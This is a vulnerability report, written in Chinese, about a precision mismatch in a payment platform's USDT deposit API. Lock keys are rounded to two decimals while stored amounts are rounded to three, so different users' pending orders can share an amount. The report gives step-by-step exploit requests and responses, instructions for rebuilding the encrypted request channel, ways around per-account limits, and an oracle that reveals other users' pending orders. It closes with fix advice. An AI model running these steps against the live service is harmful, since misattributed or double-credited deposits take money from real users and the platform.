# 808Pay/988Pay 系 mms USDT 充值建单：唯一金额锁定 round2 vs uamount round3 精度碰撞

## 漏洞概述

会员充值建单接口 `POST /api/v1/mms/front/usdt/recharge`（本系另有 `/api/v1/mms/front/usdt/orders` 列表回读、`/usdt/recharge_rate` 汇率）在使用两套取整精度：

| 用途 | 精度 | 实测口径 |
|---|---|---|
| 全局唯一金额锁定键 | `round2(HALF_UP)` | 2 位小数，全网共享 |
| 订单落库 `uamount` | `round3` | 3 位小数 |

结果：同一空闲区间内，`200.4349` 落桶 `200.43`、`200.4351` 落桶 `200.44`，两笔互相不冲突 → 各自建单成功；但两条订单 `uamount` 都被取整存成 `200.435`，在途单出现「同金额」重复。

平台按 `uamount` 对 TRON 链上入账做匹配。两条 `uamount=200.435` 且同为「已受理」的在途单共存时，一笔真实 200.435 USDT 的归属出现歧义：
- 匹配到其中一条 → 撞单方可能「截取」他人充值归属（双方均自控时 1:1 无增益；撞真实用户同额单则归属错乱）；
- 若匹配逻辑对两条在途单都入账 → 一笔付款双记，平台资金损失。

定性：业务逻辑 / 账务一致性缺陷（medium），需真实链上付款才能兑现资金影响；**不能**转化为管理员后台 / 服务器 / 数据库权限。

## 前置条件

1. 两个**当前无在途充值单**的 NORMAL 会员账号 `access_token`（注册或登录需先过 SLIDER/CONCAT 图形码；不强制实名）。
2. 能复刻本系 `/svc` 加密通道的客户端：
   - `GET /key/v3/get` 取服务器 JWK → ECDH(P-256) → HKDF(salt=32×00, info=`encryption-keys-v3-aes` / `-hmac`) → AES-256-GCM 信封；
   - 请求头：`X-Key` / `X-Sign` / `X-Encrypt-Ver: 3` / `X-Encrypt-Timestamp` / `X-Encrypt-Signature`；
   - 路径为 `/<b64url(AESGCM(path))>`，body 可明文 JSON。
3. 速率 ≤ 2.5 req/s；**每账号 60 分钟内只能出 1 单**，每个候选金额基本等于消耗一个新账号。

## 复现步骤

```http
### 0) 账号 A 确认无在途单（否则先被 15054 拦）
POST /api/v1/mms/front/usdt/orders
{"page":1,"limit":10,"tradeType":1}
→ HTTP 200 {"code":0,"data":{"total":0,...}}

### 1) 账号 A：200.4349 → 落 2 位锁定桶 200.43
POST /api/v1/mms/front/usdt/recharge
{"usdtType":"TRcontrol channel0","rate":6.64,"amount":200.4349}
→ HTTP 200 {"code":0,"msg":"操作成功","data":{
    "walletAddr":"<共享 TRON 收款地址>",
    "amount":1330.86,                     # 200.43 × 6.64  ← 锁定键按 2 位取整
    "orderNo":"RO2123339594390929408",
    "uamount":200.435,                    # 落库按 3 位取整
    "rate":6.64}}

### 2) 账号 A 回读：单已入在途
POST /api/v1/mms/front/usdt/orders
→ {"orderNo":"RO2123339594390929408","uamount":200.435,"amount":1330.86,
   "status":"已受理","timeout":60,"receiveAddr":"<共享 TRON 收款地址>"}

### 3) 账号 B（另一无在途单账号）：200.4351 → 落另一个桶 200.44，未被 15041 拦
POST /api/v1/mms/front/usdt/recharge
{"usdtType":"TRcontrol channel0","rate":6.64,"amount":200.4351}
→ HTTP 200 {"code":0,"data":{
    "amount":1330.92,                     # 200.44 × 6.64
    "orderNo":"RO2123339606592147456",
    "uamount":200.435}}                   # 同样被存成 200.435

### 4) 账号 B 回读：两条在途单共享 uamount
POST /api/v1/mms/front/usdt/orders
→ {"orderNo":"RO2123339606592147456","uamount":200.435,"amount":1330.92,
   "status":"已受理","timeout":60,"receiveAddr":"<同一共享 TRON 收款地址>"}
```

结果：两个不同 `orderNo`、不同账号、不同原始金额、不同锁定桶，但 `uamount` 均为 `200.435`，且同时「已受理」、收款地址相同 → **唯一金额不变量被击穿**。

## 取整口径对照（关键判据）

用新账号逐条打同一区间（`15041` 不消耗账号额度）：

| 请求 amount | 结果 | 推论 |
|---|---|---|
| 137.43 | 500 `{"code":15041,"msg":"该金额已被锁定请尝试其他金额"}` | 桶 137.43 已占 |
| 137.434 | 15041 | 归入 137.43 桶 |
| 137.430001 | 15041 | 归入 137.43 桶 |
| 137.4299999 | 15041 | 仍归入 137.43 桶（非截断，是 round2） |
| 137.4351 | 200 `uamount=137.435, amount=912.6` | 落 137.44 桶，成功 |

→ **lock = round2(HALF_UP)**、**uamount = round3**。

## 失败时的常见原因

- `15054 您近60分钟有存在一笔未支付的充值`：该账号已有在途单，**15054 判定先于 15041** —— 别把这种情况误判成「取整不存在」；锁桶 oracle 仅对无在途单账号有效。
- `15041 该金额已被锁定`：目标 2 位桶已被占（可能是别人），可反向当作「该金额桶是否有他人在途单」的 oracle。
- 网关拒绝 / 5xx：未复刻 `/svc` 加密信封（路径/头/timestamp/sign 任一不符）。
- 用同一账号连续换金额测取整 → 全被 15054 挡，结论假阴性。

## 影响边界

- 前端生产包（index.js）会员侧充值接口仅 `usdt/recharge`、`usdt/orders`、`usdt/recharge_rate`；充值详情 chunk 只展示 orderNo / 地址 / 费率 / 金额 / 倒计时，**无「确认到账 / 伪造回调 / 订单状态自改」端点**。
- 到账完全依赖服务端链上扫块按 `uamount` 匹配，故不可升级为后台/服务器/数据库权限。
- 资金影响只能由一笔真实 USDT 链上转账触发 —— 属授权范围外且侵害真实用户/平台资金，验证时**不要**做真实付款。

## 修复建议

1. 锁定键与 `uamount` 统一精度（都用 3 位，或直接以原始请求值做唯一键），并在 DB 对 `(uamount, status=在途)` 加唯一约束；
2. 入账匹配前对 `uamount` 做在途唯一性校验，命中多条即挂起人工处理并告警，避免歧义归属或双记；
3. 建单时规范/拒绝超过 2 位小数的金额输入，从源头消除精度碰撞面。